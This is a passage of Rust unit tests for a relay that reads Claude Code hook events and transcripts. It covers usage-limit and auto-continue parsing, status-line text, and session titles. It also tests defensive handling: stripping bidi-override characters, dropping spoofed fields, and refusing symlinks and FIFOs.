    fn a_plan_s_limit_says_when_it_resets_and_whether_the_session_goes_on_by_itself() {
        // As 2.1.358 wrote them, less what says nothing here.
        let prompt = |kind: &str| format!(r#"{{"type":"user","isSidechain":false,"origin":{{"kind":"{kind}"}}}}"#);
        let error = |at: u64, side: bool| {
            format!(
                r#"{{"isSidechain":{side},"type":"assistant","apiError":"usage_limit_reached","apiErrorParams":{{"rate_limit_info":{{"status":"rejected","resetsAt":{at},"rateLimitType":"five_hour"}}}}}}"#
            )
        };
        let notice = |says: &str| format!(r#"{{"type":"system","subtype":"informational","content":"{says}"}}"#);
        let set = notice("Usage limit reached · set to continue automatically at 6:38am");
        let read = |lines: &[String]| {
            let (limit, _) = plan_limit(&ends(&[], lines, false))?;
            Some((limit["resets_at"].as_f64()?, limit["goes_on"].as_bool()?))
        };
        let (human, own) = (prompt("human"), prompt("auto-continuation"));
        assert_eq!(read(&[human.clone(), error(90, false), set.clone()]), Some((90.0, true)));
        assert_eq!(read(&[human.clone(), error(90, false)]), Some((90.0, false)), "it waits for nobody");
        let cancelled = notice("Automatic continue cancelled · /rate-limit-options to wait again");
        assert_eq!(read(&[human.clone(), error(90, false), set.clone(), cancelled]), Some((90.0, false)));
        // It went on, and ran into it again: no second notice, but it waits again. Three times, and no more.
        let goes = notice("Usage limit reset · Continuing automatically");
        let mut lines = vec![human.clone(), error(90, false), set.clone(), goes, own.clone(), error(190, false)];
        assert_eq!(read(&lines), Some((190.0, true)));
        lines.extend([own.clone(), error(290, false), own.clone(), error(390, false)]);
        assert_eq!(read(&lines), Some((390.0, false)));
        // It says so too, before it writes the error down.
        let stopped = notice("Automatic continue stopped after repeated usage limit hits · This task will not resume");
        let early = [human.clone(), error(90, false), set.clone(), own.clone(), stopped, error(190, false)];
        assert_eq!(read(&early), Some((190.0, false)));
        lines.extend([human.clone(), error(490, false)]);
        assert_eq!(read(&lines), Some((490.0, false)), "the user began anew, without a notice");
        // A subagent's isn't the session's, and a record that only quotes one is none.
        let quoted = r#"{"type":"user","message":{"content":"\"apiError\":\"usage_limit_reached\""}}"#.to_string();
        assert_eq!(read(&[human, error(90, true), quoted]), None);
        // Another Claude Code's, that doesn't say when.
        let bare = r#"{"type":"assistant","apiError":"usage_limit_reached"}"#.to_string();
        let (limit, sure) = plan_limit(&ends(&[], &[bare, set], false)).unwrap();
        assert_eq!((limit["resets_at"].is_null(), limit["goes_on"].as_bool(), sure), (true, Some(true), true));
    }

    #[test]
    fn a_limit_is_read_once_claude_code_has_written_it_down() {
        let of = |rows: &[&str]| ends(&[], &rows.iter().map(ToString::to_string).collect::<Vec<_>>(), false);
        let (human, own) = (
            r#"{"type":"user","origin":{"kind":"human"}}"#,
            r#"{"type":"user","origin":{"kind":"auto-continuation"}}"#,
        );
        let limit = r#"{"type":"assistant","apiError":"usage_limit_reached","apiErrorParams":{"rate_limit_info":{"resetsAt":90}}}"#;
        let set =
            r#"{"subtype":"informational","content":"Usage limit reached · set to continue automatically at 9:04am"}"#;
        let again = r#"{"subtype":"informational","content":"Usage limit reached again · set to continue automatically at 9:08am"}"#;
        // Every look finds one more line in it.
        let told = |rows: &[&str]| {
            let seen = std::cell::Cell::new(1);
            let limit = plan_limit_of(|| {
                let n = seen.replace(seen.get() + 1);
                Some(of(&rows[..n.min(rows.len())]))
            });
            (limit.map(|limit| limit["goes_on"] == true), seen.get() - 1)
        };
        assert_eq!(told(&[human, limit, set]), (Some(true), 3));
        // The one before the last prompt is over.
        assert_eq!(told(&[human, limit, set, own, again, limit]).0, Some(true));
        assert!(plan_limit(&of(&[human, limit, set, own, again])).is_none());
        // It is set to nothing, and says nothing: what is known is told all the same.
        assert_eq!(told(&[human, limit]).0, Some(false));
        assert_eq!(told(&[human]).0, None);
        assert_eq!(plan_limit_of(|| None), None);
    }

    #[test]
    fn a_command_in_the_back_is_named_as_claude_code_does() {
        let named =
            |result: serde_json::Value| background_task(serde_json::json!({ "tool_response": result }).as_object()?);
        assert_eq!(
            named(serde_json::json!({ "stdout": "", "backgroundTaskId": "bhf8vac8v" })).as_deref(),
            Some("bhf8vac8v")
        );
        assert_eq!(
            named(serde_json::json!({ "taskId": "b4zrgsbnq", "persistent": false })).as_deref(),
            Some("b4zrgsbnq")
        );
        for nothing in [
            serde_json::json!({ "stdout": "backgroundTaskId" }),
            serde_json::json!("Command running in background with ID: x"),
            serde_json::json!({ "backgroundTaskId": "" }),
            serde_json::json!({ "backgroundTaskId": "a b" }),
            serde_json::json!({ "backgroundTaskId": 7 }),
        ] {
            assert_eq!(named(nothing.clone()), None, "{nothing}");
        }
        let event = br#"{"session_id":"s","tool_name":"Bash","tool_input":{"command":"npm run dev","run_in_background":true},"tool_response":{"backgroundTaskId":"b1"}}"#;
        let sent = prepare(event, "claude", "PostToolUse".into(), None, &Context::default()).unwrap().line;
        let sent: serde_json::Value = serde_json::from_str(&sent).unwrap();
        assert_eq!((sent["nobi_task"].as_str(), sent.get("tool_response")), (Some("b1"), None));
    }

    #[test]
    fn the_status_line_reports_what_it_was_given() {
        let data = serde_json::json!({
            "session_id": "s1",
            "model": { "display_name": "Opus" },
            "workspace": { "current_dir": "/w" },
            "context_window": { "used_percentage": 23.4 },
            "cost": { "total_cost_usd": 0.5 },
            "rate_limits": { "five_hour": { "used_percentage": 41.0, "resets_at": 1700000000 } },
        });
        assert_eq!(status_text(&data, words_in(None)), "Nobi · Opus · ctx 23% · 5h 41%");
        assert_eq!(status_text(&data, words_in(Some(b"tr"))), "Nobi · Opus · bağlam %23 · 5 sa %41");
        assert_eq!(status_text(&data, words_in(Some(b"de"))), "Nobi · Opus · Kontext 23 % · 5 Std. 41 %");
        let sent: serde_json::Value = serde_json::from_str(&status_payload(&data, "cli").unwrap()).unwrap();
        assert_eq!(sent["hook_event_name"], "StatusLine");
        assert_eq!(sent["entrypoint"], "cli");
        assert_eq!(sent["five_hour"]["used"], 41.0);
        assert!(sent["seven_day"]["used"].is_null());
        assert_eq!(status_text(&serde_json::json!({}), words_in(None)), "Nobi");
        assert!(status_payload(&serde_json::json!({}), "").is_none());
    }

    fn record(v: serde_json::Value) -> String {
        v.to_string()
    }

    /// A transcript's two ends, as `transcript_ends` would read them.
    fn ends(head: &[String], tail: &[String], tail_cut: bool) -> Transcript {
        Transcript { head: head.join("\n").into_bytes(), tail: tail.join("\n").into_bytes(), tail_cut }
    }

    #[test]
    fn a_session_is_named_after_its_rename_else_the_title_claude_gave_it() {
        let start =
            record(serde_json::json!({ "type": "user", "cwd": "/srv/project", "message": { "content": "hi" } }));
        let custom =
            |t: &str| record(serde_json::json!({ "type": "custom-title", "customTitle": t, "sessionId": "s" }));
        let ai = |t: &str| record(serde_json::json!({ "type": "ai-title", "aiTitle": t, "sessionId": "s" }));
        let names = |tail: &[String]| session_names(&ends(std::slice::from_ref(&start), tail, false));

        // The /rename title wins over any title Claude Code made, older or newer.
        let (title, root) = names(&[ai("Older"), custom("Renamed by me"), ai("Newer")]);
        assert_eq!(title.as_deref(), Some("Renamed by me"));
        assert_eq!(root.as_deref(), Some("/srv/project"));
        // The newest of each kind.
        assert_eq!(names(&[custom("First"), custom("Second")]).0.as_deref(), Some("Second"));
        assert_eq!(names(&[ai("Older"), ai("Newer")]).0.as_deref(), Some("Newer"));
        assert_eq!(names(std::slice::from_ref(&start)).0, None, "no title: the folder names it");

        // A line that only mentions a title is not one: a search for the marker,
        // a title record carried as a tool's input, or a broken line.
        let quoted = [
            record(serde_json::json!({ "type": "assistant", "message": { "content": [
                { "type": "tool_use", "name": "Grep", "input": { "pattern": "custom-title" } }] } })),
            record(serde_json::json!({ "type": "assistant", "message": { "content": [
                { "type": "tool_use", "name": "Write", "input": { "type": "custom-title", "customTitle": "not me" } }] } })),
            "{\"type\":\"custom-title\",\"customTitle\":\"cut".to_string(),
        ];
        let mut tail = vec![custom("Renamed by me")];
        tail.extend(quoted.iter().cloned());
        assert_eq!(names(&tail).0.as_deref(), Some("Renamed by me"));
        // An empty title is none.
        assert_eq!(names(&[ai("Claude's"), custom("  ")]).0.as_deref(), Some("Claude's"));

        // A tail read from the middle of the file starts with a fragment: never a title.
        let fragment = custom("Half a line").split_off(4);
        assert!(fragment.contains("custom-title"));
        let cut = session_names(&ends(&[], &[fragment.clone(), start.clone()], true));
        assert_eq!(cut, (None, None));
        // The folder is the first record's that has one; broken lines are skipped.
        let head = ["{ broken".to_string(), record(serde_json::json!({ "type": "summary" })), start.clone()];
        assert_eq!(session_names(&ends(&head, &[], false)).1.as_deref(), Some("/srv/project"));
    }

    #[test]
    fn a_title_is_cleaned_before_it_is_shown() {
        // Bidi controls and zero-width characters go, runs of spaces and line
        // breaks become one space, and a long title is cut.
        assert_eq!(
            clean_name("  Fix\u{202E}gnp.exe \n\n the\tlogin\u{200B} bug ", MAX_TITLE),
            "Fixgnp.exe the login bug"
        );
        assert_eq!(clean_name("\u{2066}\u{FEFF}\u{E0041}", MAX_TITLE), "");
        assert_eq!(clean_name("Çok güzel başlık 🦉", MAX_TITLE), "Çok güzel başlık 🦉");
        // Cut at a word's end rather than after a space nothing can follow.
        let long = clean_name(&"ab ".repeat(100), MAX_TITLE);
        assert_eq!(long.chars().count(), MAX_TITLE - 1);
        assert!(long.ends_with("ab"));
        assert_eq!(clean_name("é".repeat(200).as_str(), MAX_TITLE).chars().count(), MAX_TITLE);
    }

    #[test]
    fn claude_events_carry_the_title_and_never_the_transcript() {
        fn fixture(path: &str) -> Option<Transcript> {
            assert_eq!(path, "/home/dev/.claude/projects/p/s1.jsonl");
            let start = r#"{"type":"user","cwd":"/srv/project"}"#.to_string();
            let title = "{\"type\":\"custom-title\",\"customTitle\":\"Login \\u202ebug\"}".to_string();
            Some(ends(&[start], &[title], false))
        }
        let context = Context { transcript: Some(fixture), ..Context::default() };
        let event = |name: &str| {
            serde_json::json!({
                "hook_event_name": name, "session_id": "s1", "cwd": "/srv/project/sub",
                "transcript_path": "/home/dev/.claude/projects/p/s1.jsonl",
                // Only the relay names a session: an incoming title is dropped.
                "nobi_title": "spoofed", "nobi_root": "/elsewhere"
            })
            .to_string()
        };
        for name in ["SessionStart", "UserPromptSubmit", "PermissionRequest", "Notification", "Stop"] {
            let Ready { line, .. } = prepare(event(name).as_bytes(), "claude", String::new(), None, &context).unwrap();
            let v: serde_json::Value = serde_json::from_str(&line).unwrap();
            assert_eq!(v["nobi_title"], "Login bug", "{name}");
            assert_eq!(v["nobi_root"], "/srv/project", "{name}");
            assert!(v.get("transcript_path").is_none(), "{name}");
        }
        // Other events, other agents and a relay that reads nothing: no name at all.
        for (name, provider, context) in [
            ("PreToolUse", "claude", &context),
            ("UserPromptSubmit", "codex", &context),
            ("UserPromptSubmit", "claude", &Context::default()),
        ] {
            let Ready { line, .. } = prepare(event(name).as_bytes(), provider, String::new(), None, context).unwrap();
            let v: serde_json::Value = serde_json::from_str(&line).unwrap();
            assert!(v.get("nobi_title").is_none() && v.get("nobi_root").is_none(), "{name} {provider}");
            assert!(v.get("transcript_path").is_none());
        }
    }

    #[test]
    fn only_the_two_ends_of_a_plain_jsonl_file_are_read() {
        let dir = std::env::temp_dir().join(format!("nobi-transcript-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("s1.jsonl");
        // A first record with the folder, 300 KB of conversation, then the title.
        let mut text = String::from("{\"type\":\"user\",\"cwd\":\"/srv/project\"}\n");
        let filler = format!("{{\"type\":\"assistant\",\"message\":\"{}\"}}\n", "x".repeat(990));
        for _ in 0..300 {
            text.push_str(&filler);
        }
        text.push_str("{\"type\":\"ai-title\",\"aiTitle\":\"Long session\"}\n");
        std::fs::write(&path, &text).unwrap();
        let read = transcript_ends(&path).expect("a plain file");
        assert_eq!(read.head.len() as u64, TRANSCRIPT_HEAD);
        assert_eq!(read.tail.len() as u64, TRANSCRIPT_TAIL);
        assert!(read.tail_cut);
        let (title, root) = session_names(&read);
        assert_eq!((title.as_deref(), root.as_deref()), (Some("Long session"), Some("/srv/project")));
        // The bounded read gives the same.
        assert!(read_transcript(&path.to_string_lossy()).is_some());
        assert_eq!(first_message(&read), None, "no record in it has an id");

        // The first message's id, which a branch of the session has too: after the lines on the
        // session itself, and nothing that isn't one.
        let id = "7905523e-d1e5-4674-bc75-458fed3fecb0";
        for (first, want) in [(id, Some(id)), ("x\\n{}", None), ("1", None)] {
            let lines =
                format!("{{\"type\":\"mode\",\"uuid\":\"0000-mode\"}}\n{{\"type\":\"user\",\"uuid\":\"{first}\"}}\n");
            let of = Transcript { head: lines.into_bytes(), tail: Vec::new(), tail_cut: false };
            assert_eq!(first_message(&of).as_deref(), want, "{first}");
        }

        // A small file is read whole, from both ends.
        let small = dir.join("small.jsonl");
        std::fs::write(&small, "{\"type\":\"user\",\"cwd\":\"/w\"}\n").unwrap();
        assert!(!transcript_ends(&small).unwrap().tail_cut);

        // Anything else is not read: another extension, a relative path, a folder.
        let other = dir.join("notes.txt");
        std::fs::write(&other, &text).unwrap();
        assert!(transcript_ends(&other).is_none());
        assert!(transcript_ends(Path::new("s1.jsonl")).is_none());
        let folder = dir.join("folder.jsonl");
        std::fs::create_dir_all(&folder).unwrap();
        assert!(transcript_ends(&folder).is_none());
        assert!(transcript_ends(&dir.join("missing.jsonl")).is_none());
        #[cfg(unix)]
        {
            // Neither a link nor a FIFO: a FIFO's open would wait for a writer.
            let link = dir.join("link.jsonl");
            std::os::unix::fs::symlink(&path, &link).unwrap();
            assert!(transcript_ends(&link).is_none());
            let fifo = dir.join("fifo.jsonl");
            let c = std::ffi::CString::new(fifo.to_string_lossy().as_bytes()).unwrap();
            assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
            let started = std::time::Instant::now();
            assert!(read_transcript(&fifo.to_string_lossy()).is_none());
            assert!(started.elapsed() < Duration::from_secs(1));
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}
